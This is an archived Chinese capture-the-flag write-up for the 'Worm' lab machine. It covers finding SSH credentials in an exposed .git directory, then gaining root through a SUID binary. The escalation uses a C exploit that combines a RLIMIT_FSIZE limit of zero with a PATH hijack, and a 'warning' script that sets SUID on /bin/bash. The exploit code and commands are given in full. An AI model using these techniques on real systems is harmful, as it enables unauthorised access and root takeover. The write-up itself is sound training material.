---
title: Worm[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Worm
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 利用.git泄露获取SSH凭据，通过逆向分析SUID程序`/opt/write`，结合RLIMIT_FSIZE资源限制与PATH劫持触发`system("warning")`实现权限提升，最终获取root权限。
license: 版权归原作者所有
content_hash: sha256:def36b12f8fcf3b7643ea38047f2941ea7d4bee12b132ebaeb04e3de355d543e
---

> **原文标题**：Worm[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Worm>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

bash

```bash
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.31.161  08:00:27:22:4e:e3       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.31.161
7
```

bash

```bash
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-21 03:36 EST
4Nmap scan report for Worm (192.168.31.161)
5Host is up (0.0012s latency).
6Not shown: 998 closed tcp ports (reset)
7PORT   STATE SERVICE VERSION
822/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1380/tcp open  http    Apache httpd 2.4.62 ((Debian))
14| http-git:
15|   192.168.31.161:80/.git/
16|     Git repository found!
17|     Repository description: Unnamed repository; edit this file 'description' to name the...
18|_    Last commit message: 4
19|_http-title: Site doesn't have a title (text/html).
20|_http-server-header: Apache/2.4.62 (Debian)
21MAC Address: 08:00:27:22:4E:E3 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
22Device type: general purpose|router
23Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
24OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
25OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
26Network Distance: 1 hop
27Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
28
29TRACEROUTE
30HOP RTT     ADDRESS
311   1.24 ms Worm (192.168.31.161)
32
33OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
34Nmap done: 1 IP address (1 host up) scanned in 8.39 seconds
```

# .git 泄露

cmd

```cmd
1python git_dumper.py http://192.168.31.161/.git/ ./worm
2[-] Testing http://192.168.31.161/.git/HEAD [200]
3[-] Testing http://192.168.31.161/.git/ [200]
4[-] Fetching .git recursively
5[-] Fetching http://192.168.31.161/.git/ [200]
6[-] Fetching http://192.168.31.161/.gitignore [404]
7[-] http://192.168.31.161/.gitignore responded with status code 404
8[-] Fetching http://192.168.31.161/.git/config [200]
9[-] Fetching http://192.168.31.161/.git/hooks/ [200]
10[-] Fetching http://192.168.31.161/.git/index [200]
11[-] Fetching http://192.168.31.161/.git/HEAD [200]
12[-] Fetching http://192.168.31.161/.git/info/ [200]
13[-] Fetching http://192.168.31.161/.git/branches/ [200]
14[-] Fetching http://192.168.31.161/.git/description [200]
15[-] Fetching http://192.168.31.161/.git/COMMIT_EDITMSG [200]
16[-] Fetching http://192.168.31.161/.git/logs/ [200]
17[-] Fetching http://192.168.31.161/.git/objects/ [200]
18[-] Fetching http://192.168.31.161/.git/refs/ [200]
19[-] Fetching http://192.168.31.161/.git/hooks/fsmonitor-watchman.sample [200]
20[-] Fetching http://192.168.31.161/.git/hooks/post-update.sample [200]
21[-] Fetching http://192.168.31.161/.git/hooks/pre-merge-commit.sample [200]
22[-] Fetching http://192.168.31.161/.git/hooks/pre-commit.sample [200]
23[-] Fetching http://192.168.31.161/.git/hooks/pre-push.sample [200]
24[-] Fetching http://192.168.31.161/.git/hooks/pre-receive.sample [200]
25[-] Fetching http://192.168.31.161/.git/hooks/pre-applypatch.sample [200]
26[-] Fetching http://192.168.31.161/.git/hooks/prepare-commit-msg.sample [200]
27[-] Fetching http://192.168.31.161/.git/hooks/commit-msg.sample [200]
28[-] Fetching http://192.168.31.161/.git/hooks/push-to-checkout.sample [200]
29[-] Fetching http://192.168.31.161/.git/hooks/update.sample [200]
30[-] Fetching http://192.168.31.161/.git/info/exclude [200]
31[-] Fetching http://192.168.31.161/.git/logs/HEAD [200]
32[-] Fetching http://192.168.31.161/.git/logs/refs/ [200]
33[-] Fetching http://192.168.31.161/.git/refs/heads/ [200]
34[-] Fetching http://192.168.31.161/.git/refs/tags/ [200]
35[-] Fetching http://192.168.31.161/.git/hooks/applypatch-msg.sample [200]
36[-] Fetching http://192.168.31.161/.git/objects/03/ [200]
37[-] Fetching http://192.168.31.161/.git/objects/8b/ [200]
38[-] Fetching http://192.168.31.161/.git/objects/1e/ [200]
39[-] Fetching http://192.168.31.161/.git/objects/52/ [200]
40[-] Fetching http://192.168.31.161/.git/objects/b2/ [200]
41[-] Fetching http://192.168.31.161/.git/objects/c6/ [200]
42[-] Fetching http://192.168.31.161/.git/objects/ce/ [200]
43[-] Fetching http://192.168.31.161/.git/objects/info/ [200]
44[-] Fetching http://192.168.31.161/.git/objects/e9/ [200]
45[-] Fetching http://192.168.31.161/.git/objects/pack/ [200]
46[-] Fetching http://192.168.31.161/.git/logs/refs/heads/ [200]
47[-] Fetching http://192.168.31.161/.git/refs/heads/master [200]
48[-] Fetching http://192.168.31.161/.git/objects/8b/25a83d02aa6707f75d8fa7721ae4a999010ded [200]
49[-] Fetching http://192.168.31.161/.git/objects/1e/0f35c5f74fa99bfff05187488e76bc6c072db6 [200]
50[-] Fetching http://192.168.31.161/.git/objects/03/5a8ed549d7759749e3795e6234b0850133cd9e [200]
51[-] Fetching http://192.168.31.161/.git/objects/03/b069b6beb2eec425651cfc69602d3dc45c49c7 [200]
52[-] Fetching http://192.168.31.161/.git/objects/52/8240ae24a5db58dc12a128a8a0a3de50572174 [200]
53[-] Fetching http://192.168.31.161/.git/objects/ce/0df0104ba2e23e9a749aab4622b342104934de [200]
54[-] Fetching http://192.168.31.161/.git/objects/b2/0ebc0e54047f39e739f50e21837b154cd4c6b9 [200]
55[-] Fetching http://192.168.31.161/.git/objects/c6/2011ddce452510565029bc4d4a412c2650dce6 [200]
56[-] Fetching http://192.168.31.161/.git/objects/c6/2888da183b18a51c52bbfdad3d448fe2da2a86 [200]
57[-] Fetching http://192.168.31.161/.git/objects/e9/a18ec87eb40be80165cb27cce8bd0b7ba88f0b [200]
58[-] Fetching http://192.168.31.161/.git/logs/refs/heads/master [200]
59[-] Fetching http://192.168.31.161/.git/hooks/pre-rebase.sample [200]
60[-] Sanitizing .git/config
61[-] Running git checkout .
62Updated 2 paths from the index
```

在第二次 git 提交的 `creds.txt` 找到：

text

```
1june
2mTdwC2mn94UlBr31y56t
```

ssh 连接

bash

```bash
1┌──(root㉿kali)-[~]
2└─# ssh june@$IP
3june@192.168.31.161's password: mTdwC2mn94UlBr31y56t
4Linux Worm 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
5
6The programs included with the Debian GNU/Linux system are free software;
7the exact distribution terms for each program are described in the
8individual files in /usr/share/doc/*/copyright.
9
10Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
11permitted by applicable law.
12Last login: Wed Jan 21 04:07:47 2026 from 192.168.31.58
13june@Worm:~$ id
14uid=1000(june) gid=1000(june) groups=1000(june)
15june@Worm:~$ cat user.txt
16flag{user-e1c65e4d4ef5f4834934b51fa7aa7d71}
```

# 提权

检查 SUID

bash

```bash
1june@Worm:~$ find / -perm -u=s -type f 2>/dev/null
2/usr/bin/chsh
3/usr/bin/chfn
4/usr/bin/newgrp
5/usr/bin/gpasswd
6/usr/bin/mount
7/usr/bin/su
8/usr/bin/umount
9/usr/bin/pkexec
10/usr/bin/sudo
11/usr/bin/passwd
12/usr/lib/dbus-1.0/dbus-daemon-launch-helper
13/usr/lib/eject/dmcrypt-get-device
14/usr/lib/openssh/ssh-keysign
15/usr/libexec/polkit-agent-helper-1
16/opt/write
```

`/opt/write` 可疑

bash

```bash
1june@Worm:~$ ls -la /opt/
2total 28
3drwxr-xr-x  2 root root  4096 Jan 21 04:39 .
4drwxr-xr-x 18 root root  4096 Mar 18  2025 ..
5-rwsr-sr-x  1 root root 17104 Jan 20 09:47 write
```

拿出来逆向分析

无壳，C 写的，估计是个 pwn 题，先看看 main 函数

c

```c
1int __fastcall main(int argc, const char **argv, const char **envp)
2{
3  size_t n; // rax
4  int fd; // [rsp+24h] [rbp-Ch]
5  char *s; // [rsp+28h] [rbp-8h]
6
7  if ( argc != 2 )
8  {
9    fprintf(stderr, "Usage: %s \"message to write\"\n", *argv);
10    exit(1);
11  }
12  s = (char *)argv[1];
13  if ( setuid(0) < 0 )
14  {
15    perror("setuid(0) failed");
16    exit(1);
17  }
18  fd = open("/opt/welcome.txt", 577, 420);
19  if ( fd < 0 )
20  {
21    perror("Failed to open /opt/welcome.txt");
22    if ( setuid(0) < 0 )
23    {
24      perror("setuid(0) failed before calling warning");
25      exit(1);
26    }
27    system("warning");
28    exit(1);
29  }
30  n = strlen(s);
31  if ( write(fd, s, n) < 0 )
32  {
33    perror("Failed to write to file");
34    close(fd);
35    if ( setuid(0) < 0 )
36    {
37      perror("setuid(0) failed before calling warning");
38      exit(1);
39    }
40    system("warning");
41    exit(1);
42  }
43  close(fd);
44  puts("Message successfully written to /opt/welcome.txt");
45  return 0;
46}
```

程序存在两个关键问题，组合后可导致提权：

c

```c
1size_t n = strlen(argv[1]);
2if (write(fd, argv[1], n) < 0) {
3    system("warning");
4    exit(1);
5}
```

1. **不安全的 `system()` 调用**：
   在错误处理分支中，程序调用了 `system("warning")`。由于使用了相对路径（没有 `/`），`system` 函数会在环境变量 `PATH` 指定的目录中查找名为 `warning` 的可执行文件，因此可以通过修改 `PATH` 环境变量来劫持执行流。
2. **错误处理逻辑可达性**：
   漏洞代码位于 `if (write(...) < 0)` 分支中。正常情况下 root 权限的进程写入 `/opt/welcome.txt` 几乎总是成功的。我们需要在不破坏程序启动的前提下让 `write` 函数失败。

可以利用 Linux 的资源限制机制进入漏洞分支，Linux 允许通过 `setrlimit` 系统调用限制进程可以使用的资源。其中 `RLIMIT_FSIZE` 用于限制进程可以创建的最大文件大小（以字节为单位）。

攻击策略如下：

1. **设置文件大小限制为 0**：在父进程中将 `RLIMIT_FSIZE` 设置为 0。
2. **忽略 SIGXFSZ 信号**：默认情况下，当进程试图写入超过限制的数据时，内核会发送 `SIGXFSZ` 信号杀死进程。我们需要忽略该信号，迫使 `write` 函数返回 `-1` (错误码 `EFBIG`) 而不是导致程序崩溃。
3. **劫持 PATH**：将当前目录 `.` 添加到环境变量 `PATH` 的最前面。
4. **执行目标程序**：通过 `execve` 调用 `/opt/write`。子进程会继承父进程的资源限制和信号处理设置。

先准备一个名为 `warning` 的恶意脚本，当漏洞触发时它将被 root 执行，我们的目标是给 `/bin/bash` 添加 SUID 权限，以便后续随时获取 root shell

bash

```bash
1cd /tmp
2echo '#!/bin/bash' > warning
3echo 'chmod u+s /bin/bash' >> warning
4chmod +x warning
```

用 C 编写 exp 实现“设置资源限制 -> 设置环境变量 -> 执行目标”的逻辑

c

```c
1#include <stdio.h>
2#include <stdlib.h>
3#include <unistd.h>
4#include <signal.h>
5#include <sys/resource.h>
6
7int main() {
8    // 1. 忽略 SIGXFSZ 信号
9    // 如果不忽略，write 超过大小时程序会被系统直接 Kill，无法执行后续 system()
10    signal(SIGXFSZ, SIG_IGN);
11
12    // 2. 将最大文件大小限制 (RLIMIT_FSIZE) 设置为 0
13    struct rlimit lim;
14    lim.rlim_cur = 0;
15    lim.rlim_max = 0;
16    if (setrlimit(RLIMIT_FSIZE, &lim) != 0) {
17        perror("setrlimit failed");
18        exit(1);
19    }
20
21    // 3. 构建环境变量，劫持 PATH 指向当前目录 (.)
22    char *envp[] = {"PATH=.:/usr/bin:/bin", NULL};
23
24    // 4. 目标程序参数
25    char *argv[] = {"/opt/write", "pwn", NULL};
26
27    printf("[*] Launching attack: RLIMIT_FSIZE=0, PATH=.\n");
28
29    // 5. 执行 SUID 目标程序
30    execve("/opt/write", argv, envp);
31
32    // 如果 execve 返回，说明出错了
33    perror("execve failed");
34    return 1;
35}
```

编译并运行

bash

```bash
1gcc exp.c -o exp
2./exp
```

检查 `/bin/bash` 是否成功被修改：

bash

```bash
1june@Worm:/tmp$ ls -la /bin/bash
2-rwsr-xr-x 1 root root 1168776 Apr 18  2019 /bin/bash
```

使用 `-p` 参数启动 shell 维持 root 权限：

bash

```bash
1june@Worm:/tmp$ /bin/bash -p
2bash-5.0# id
3uid=1000(june) gid=1000(june) euid=0(root) groups=1000(june)
4bash-5.0# cat /root/root.txt
5flag{root-415fd5c8fdc9e94be02839e3afd69720}
```
